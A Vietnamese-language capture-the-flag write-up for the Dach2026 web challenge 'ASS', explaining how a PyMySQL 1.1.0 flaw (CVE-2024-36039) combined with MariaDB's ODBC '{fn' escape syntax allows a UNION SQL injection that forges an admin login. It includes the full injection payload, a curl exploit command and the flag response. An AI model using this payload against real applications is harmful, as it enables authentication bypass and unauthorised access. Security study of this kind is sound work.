---
title: "CTF Write-up: ASS (Authentication Service System) - Dach2026"
date: 2026-03-20
category: Web Exploitation
tags: [CTF, Web, SQLi, CVE-2024-36039, PyMySQL, MariaDB]
---

# 📝 CTF Write-up: ASS (Authentication Service System)

**Challenge:** ASS (Authentication Service System v4.5.5 Enterprise Edition)  
**Event:** Dach2026  
**Category:** Web Exploitation  
**Core Concepts:** CVE-2024-36039 (PyMySQL), Object Injection / Type Confusion, MariaDB ODBC Escape Sequence Bypass, SQL Injection (UNION).  

---

## 1. Reconnaissance & Phân tích tĩnh

Nhìn vào source code được cung cấp, điểm đáng chú ý đầu tiên nằm ở file cấu hình môi trường. Ứng dụng đang sử dụng `PyMySQL==1.1.0`. Phiên bản này dính một lỗ hổng rất thú vị là **CVE-2024-36039**, liên quan đến cách thư viện này xử lý dữ liệu kiểu `dict` (dictionary) chứa các object làm khóa (keys).

Tại endpoint xác thực `/api/auth`, server nhận đầu vào là một chuỗi JSON và xử lý qua hàm `unpack()`. 
Hàm `unpack()` đệ quy qua các key và value của dictionary để kiểm tra xem chúng có khớp với định dạng của hàm `User.to_user` hay không.

Nếu một chuỗi khớp với Regular Expression `r'^[\/\w:\.^\*@]{4,10},[\/\w:\.^\*@]{7,},[A-Z]{2}$'`, nó sẽ được khởi tạo thành đối tượng `User`. 

**Điểm mù bảo mật:** Khi thực thi truy vấn cơ sở dữ liệu, tham số `user` (lúc này là một list chứa dictionary) được truyền trực tiếp vào placeholder `%s` thông qua `query_handler(sql, cur, (user,))`. 
Do lỗi của PyMySQL 1.1.0, khi cố gắng serialize dictionary này thành chuỗi SQL, nếu key là một object (ở đây là `User`), nó sẽ gọi trực tiếp phương thức `__str__` của object đó mà **không tự động bọc dấu nháy đơn (escape)**.

Phương thức `__str__` của class `User` trả về chuỗi định dạng `f'{self.principal},{self.region}'`. Kết quả là chuỗi SQL được sinh ra sẽ chứa một dictionary thô không an toàn: `{chuoi_khong_co_nhay_don: 'gia_tri_co_nhay_don'}`.

## 2. Vượt rào cú pháp MariaDB (The ODBC Trick)

Khi PyMySQL đẩy chuỗi `{chuoi_khong_co_nhay_don: 'gia_tri'}` vào truy vấn `SELECT`, MariaDB lập tức báo lỗi Syntax. Lý do là vì dấu ngoặc nhọn `{` trong MariaDB được dành riêng cho **ODBC escape sequence** (một chuẩn cú pháp mở rộng).

Để MariaDB bỏ qua và không báo lỗi, chuỗi đi liền sau dấu `{` phải là một từ khóa ODBC hợp lệ (ví dụ: `d`, `t`, `ts`, `fn`). Trong trường hợp này, ta có thể tận dụng `fn` (đại diện cho scalar function).

Tuy nhiên, làm sao để nhét `fn` vào key mà vẫn vượt qua được regex khắt khe của `User.to_user`? Ta chia payload như sau:
* **Phần 1 (4-10 ký tự):** `fn/*` (Vừa chứa `fn` cho ODBC, vừa mở đầu một SQL comment `/*`).
* **Phần 2 (>=7 ký tự):** `1234567` (Giá trị padding).
* **Phần 3 (2 ký tự):** `US` (Mã vùng hợp lệ).

Ghép lại ta được key: `"fn/*,1234567,US"`. Chuỗi này hoàn toàn match với regex.
Khi `__str__` được gọi trong quá trình serialize, nó sẽ trả về `fn/*,US`.

## 3. Khai thác & Ghép nối Payload

Lúc này, vế key trong dictionary đã trở thành `fn/*,US`. Vế value của dictionary (chính là chuỗi SQL Injection của chúng ta) sẽ nằm ngay sau dấu hai chấm.

Cấu trúc chuỗi SQL mà PyMySQL nhúng vào MariaDB sẽ có dạng:
```sql
... WHERE (BINARY CONCAT(principal, ',', region) = {fn/*,US: "'<PAYLOAD_CỦA_CHÚNG_TA>'"})
```

Ta thiết kế `<PAYLOAD_CỦA_CHÚNG_TA>` như sau:
```sql
*/ 1 } ) UNION SELECT 1, 0x61646d696e, SHA2(0x70617373, 256), 0x5553, 1 -- 
```

**Quá trình MariaDB phân tích (parse) chuỗi này:**
1.  `{fn` : Nhận diện bắt đầu một hàm ODBC.
2.  `/*,US: "'` : Bị phớt lờ hoàn toàn vì nằm gọn trong block comment.
3.  `*/` : Kết thúc comment.
4.  ` 1 }` : Hoàn tất hàm ODBC thành `{fn 1}` (trả về giá trị `1`).
5.  ` )` : Đóng ngoặc đơn của mệnh đề `WHERE` nguyên thủy trong source code `(BINARY CONCAT(...) = %s)`.
6.  `UNION SELECT 1, 0x61646d696e, SHA2(0x70617373, 256), 0x5553, 1` : Ta chủ động tiêm 5 cột giả lập để khớp với cấu trúc của bảng `users`. Trong đó:
    * `0x61646d696e`: Mã HEX của chữ `admin` (tránh dùng dấu nháy đơn làm gãy chuỗi).
    * `SHA2(0x70617373, 256)`: Băm chữ `pass` trực tiếp trong database.
    * Cột cuối cùng là `1`: Đặt cờ `admin = TRUE`.
7.  `-- ` : Comment bỏ toàn bộ phần rác (gồm key `token` và các dấu ngoặc đóng của dictionary) do PyMySQL sinh ra ở phía sau.

## 4. Kết quả Thực thi

Ta đẩy payload JSON hoàn chỉnh chứa key đặc biệt và key `"token": "pass"`. Khóa `token` này là bắt buộc để thỏa mãn logic kiểm tra mật khẩu của backend ở dòng code `res['token'] == password_hash(user.get('token'))`.

**Lệnh khai thác:**
```bash
curl -X POST https://rcfo6yyo5qdap2jv2f7f6cnjbx-5000-ass.challenge.cscg.live/api/auth \
     -H "Content-Type: application/json" \
     -d '[{
         "fn/*,1234567,US": "*/ 1 } ) UNION SELECT 1, 0x61646d696e, SHA2(0x70617373, 256), 0x5553, 1 -- ",
         "token": "pass"
     }]'
```

**Response trả về:**
```json
{"err":false,"msg":"dach2026{oh_y0u_f0und_th3_h0le_in_0ur_ASS_backend_and_g0t_th3_fl4g_auV2QdkaprfJORKB4y6iwzDTsOUKq2RB}"}
```

Hệ thống đã bị đánh lừa rằng chúng ta là admin hợp lệ, và Flag đã được lấy thành công!